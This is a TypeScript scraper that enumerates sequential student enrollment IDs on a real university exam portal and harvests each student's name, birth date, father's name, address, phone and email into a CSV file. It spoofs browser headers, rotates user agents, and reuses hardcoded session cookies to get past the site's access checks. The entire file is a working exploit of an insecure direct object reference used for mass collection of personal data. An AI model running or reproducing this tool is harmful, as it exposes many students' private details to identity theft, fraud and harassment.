import fs from "fs";
import { promisify } from "util";

const writeFile = promisify(fs.writeFile);
const appendFile = promisify(fs.appendFile);

type ResultRow = {
  id: string;
  status: string;
  statusCode?: number;
  length?: number;
  note?: string;
  url?: string;
};

const USER_AGENTS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.4 Safari/605.1.15",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
];

// Example cookie pool - you can add real cookies here or pass via env
const COOKIE_POOL = [
  "ASPSESSIONIDSEADRCCC=DCOKDOFCPPIAJJPAOIFCHPGK; ASPSESSIONIDAUSBRSCS=PKHJGGMCBADLGCKAEDEPNBCJ",
];

function color(text: string, code: number) {
  return `\u001b[${code}m${text}\u001b[0m`;
}

function padNumber(num: number, len: number) {
  return String(num).padStart(len, "0");
}

function incrementId(base: string, offset: number) {
  const m = base.match(/(\d+)$/);
  if (!m) return base + String(offset);
  const num = m[1];
  const prefix = base.slice(0, -num.length);
  const next = Number(num) + offset;
  return prefix + padNumber(next, num.length);
}

async function writeCsvHeader(path: string) {
  const header =
    "id,enrollment,name,dob,sex,branch,center,father,address,address1,city,state,pincode,contact,email,url\n";
  await writeFile(path, header, { encoding: "utf8" });
}

async function appendCsv(path: string, row: ResultRow) {
  // If `row.note` contains parsed JSON, we'll use that to populate columns.
  let parsed: Record<string, string> | null = null;
  try {
    parsed = row.note ? JSON.parse(row.note) : null;
  } catch {
    parsed = null;
  }

  const values = [
    parsed?.enrollment ?? "",
    parsed?.name ?? "",
    parsed?.dob ?? "",
    parsed?.sex ?? "",
    parsed?.branch ?? "",
    parsed?.center ?? "",
    parsed?.father ?? "",
    parsed?.address ?? "",
    parsed?.address1 ?? "",
    parsed?.city ?? "",
    parsed?.state ?? "",
    parsed?.pincode ?? "",
    parsed?.contact ?? "",
    parsed?.email ?? "",
    row.url ?? "",
  ];

  const esc = (s: string) => `"${String(s ?? "").replace(/"/g, '""')}"`;
  const line = `${esc(row.id)},${values.map(esc).join(",")}\n`;
  await appendFile(path, line, { encoding: "utf8" });
}

function hasValidEno(html: string, expected: string) {
  // Match <input ... name='eno' ... value='A23101PBM6173'>
  // Accept quoted or unquoted value attributes (value="..." or value=...)
  const m = html.match(
    /<input[^>]*\bname\s*=\s*(?:"|')?eno(?:"|')?[^>]*\bvalue\s*=\s*(?:"|')?([^"'\s>]+)(?:"|')?/i
  );
  if (!m) return false;
  const found = m[1].trim();
  return found === expected;
}

function extractLabel(html: string, label: string) {
  const patterns = [
    new RegExp(
      `<b>\\s*${label}\\s*:\\s*<\\/b>\\s*<\\/span>\\s*<\\/td>\\s*<td[^>]*>\\s*<span[^>]*>\\s*([^<]+)`,
      "i"
    ),
    new RegExp(
      `<b>\\s*${label}\\s*:\\s*<\\/b>\\s*</span>\\s*</td>\\s*<td[^>]*>([^<]+)`,
      "i"
    ),
    new RegExp(
      `<b>\\s*${label}\\s*:\\s*<\\/b>\\s*</span>\\s*</td>\\s*<td[^>]*>\\s*<span[^>]*>\\s*([^<]+)`,
      "i"
    ),
  ];
  for (const p of patterns) {
    const m = html.match(p);
    if (m && m[1]) return m[1].trim();
  }
  return "";
}

function parseContactAndEmail(html: string) {
  const contact =
    (html.match(/<b>\s*Contact No\s*:?\s*<\/b>\s*([^<\s]+)/i) || [])[1] || "";
  const email =
    (html.match(/<b>\s*Mail id\s*:?\s*<\/b>\s*([^<\s]+)/i) || [])[1] || "";
  return { contact: contact.trim(), email: email.trim() };
}

function parseFields(html: string) {
  // Remove non-breaking spaces/entities so parsed values don't include them
  html = html.replace(/&nbsp;|&#160;/gi, "");
  const enrollment = extractLabel(html, "Enrollment number");
  const name = extractLabel(html, "Name");
  const dob = extractLabel(html, "Date of Birth");
  const sex = extractLabel(html, "Sex");
  const branch = extractLabel(html, "Branch");
  const center =
    extractLabel(html, "Present Exam Center") ||
    extractLabel(html, "Present Exam Center:");
  const father = extractLabel(html, "Father Name");
  const address = extractLabel(html, "Address");
  const address1 = extractLabel(html, "Address1");
  const city = extractLabel(html, "City");
  const state = extractLabel(html, "State");
  const pincode =
    (html.match(
      /<b>\s*Pin code\s*:?\s*<\/b>\s*<\/span>\s*<td[^>]*>\s*<span[^>]*>\s*([^<]+)/i
    ) || [])[1] || extractLabel(html, "Pin code");
  const { contact, email } = parseContactAndEmail(html);

  const parsed = {
    enrollment: enrollment.trim(),
    name: name.trim(),
    dob: dob.trim(),
    sex: sex.trim(),
    branch: branch.trim(),
    center: center.trim(),
    father: father.trim(),
    address: address.trim(),
    address1: address1.trim(),
    city: city.trim(),
    state: state.trim(),
    pincode: (pincode || "").toString().trim(),
    contact: contact || "",
    email: email || "",
    _rawNote: "",
  };
  parsed._rawNote = html.replace(/\s+/g, " ").slice(0, 200);
  return parsed;
}

async function fetchWithBrowserHeaders(
  url: string,
  ua: string,
  cookie: string
) {
  const headers: Record<string, string> = {
    Accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
    "Accept-Language": "en-IN,en;q=0.9,en-GB;q=0.8",
    "User-Agent": ua,
    "Cache-Control": "no-cache",
    Cookie: cookie,
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Upgrade-Insecure-Requests": "1",
  };

  return fetch(url, {
    method: "GET",
    headers,
  });
}

async function main() {
  const args = process.argv.slice(2);
  const startId = args[0] || "A23101PBM6177";
  const countArg = args[1];
  const out = args[2] || "output.csv";

  // Determine count. If user passes 'all'|'full'|'max'|'0', iterate entire numeric suffix space
  let count: number;
  const tryAll =
    typeof countArg === "string" &&
    ["all", "full", "max", "0"].includes(countArg.toLowerCase());
  if (tryAll) {
    const m = startId.match(/(\d+)$/);
    if (!m) {
      console.error(
        "Cannot iterate 'all' because start id has no trailing digits."
      );
      process.exit(1);
    }
    const startNum = Number(m[1]);
    const width = m[1].length;
    const maxNum = Math.pow(10, width) - 1;
    count = maxNum - startNum + 1;
    console.log(
      color(
        `Iterating full range for numeric suffix width=${width}: ${startNum}..${maxNum} (${count} ids)`,
        36
      )
    );
  } else {
    count = Number(countArg ?? 10);
    if (Number.isNaN(count) || count < 1) count = 10;
  }
  const maxRetries = 3;

  console.log(color("Fetch-to-CSV script starting", 36));
  console.log(`Start id: ${startId}, count: ${count}, out: ${out}`);

  await writeCsvHeader(out);

  let successes = 0;
  let failures = 0;

  for (let i = 0; i < count; i++) {
    const id = incrementId(startId, i);
    const url = `https://exam.unom.ac.in/ideMBAexam/Pgappprint.asp?id=${encodeURIComponent(
      id
    )}&id1=&idk=app`;

    let attempt = 0;
    let ok = false;
    let lastNote = "";
    while (attempt < maxRetries && !ok) {
      const ua = USER_AGENTS[attempt % USER_AGENTS.length];
      const cookie = COOKIE_POOL[attempt % COOKIE_POOL.length] || "";

      process.stdout.write(
        `\rProcessing ${i + 1}/${count} id=${id} attempt=${attempt + 1} `
      );
      try {
        const res = await fetchWithBrowserHeaders(url, ua, cookie);
        const status = res.status;

        if (status === 200) {
          const text = await res.text();
          // check whether this is a valid enrollment page (hidden input 'eno')
          if (hasValidEno(text, id)) {
            const parsed = parseFields(text);
            await appendCsv(out, {
              id,
              status: "ok",
              statusCode: 200,
              length: text.length,
              // store parsed fields as JSON in note so appendCsv can consume
              note: JSON.stringify(parsed),
              url,
            });
            console.log(color(`\n[OK] ${id} (len=${text.length})`, 32));
            successes++;
            ok = true;
          } else {
            // Page doesn't contain expected enrollment info — treat as invalid id
            console.log(
              color(`\n[SKIP] ${id} appears invalid (login/redirect)`, 33)
            );
            ok = true; // move on
          }
        } else if (status === 429) {
          lastNote = `rate-limited (${status})`;
          console.log(
            color(`\n[WARN] ${id} rate-limited, status=${status}`, 33)
          );
          attempt++;
          await new Promise((r) => setTimeout(r, 1000 * attempt));
        } else if (status >= 500) {
          lastNote = `server-error (${status})`;
          console.log(color(`\n[WARN] ${id} server error ${status}`, 33));
          attempt++;
          await new Promise((r) => setTimeout(r, 500 * attempt));
        } else {
          // other non-200 responses (e.g., 302/404)
          lastNote = `status-${status}`;
          console.log(color(`\n[INFO] ${id} status=${status}`, 36));
          ok = true; // consider handled
        }
      } catch (err: unknown) {
        lastNote = err instanceof Error ? err.message : String(err);
        console.log(color(`\n[ERR] ${id} error: ${lastNote}`, 31));
        attempt++;
        await new Promise((r) => setTimeout(r, 750 * attempt));
      }
    }

    if (!ok) {
      failures++;
      console.log(color(`Failed id=${id} after ${maxRetries} attempts`, 31));
    }
  }

  console.log(
    color(`\nDone. Successes: ${successes}, Failures: ${failures}`, 36)
  );
  console.log(`CSV written to ${out}`);
}

main().catch((e) => {
  console.error("Fatal:", e);
  process.exit(1);
});
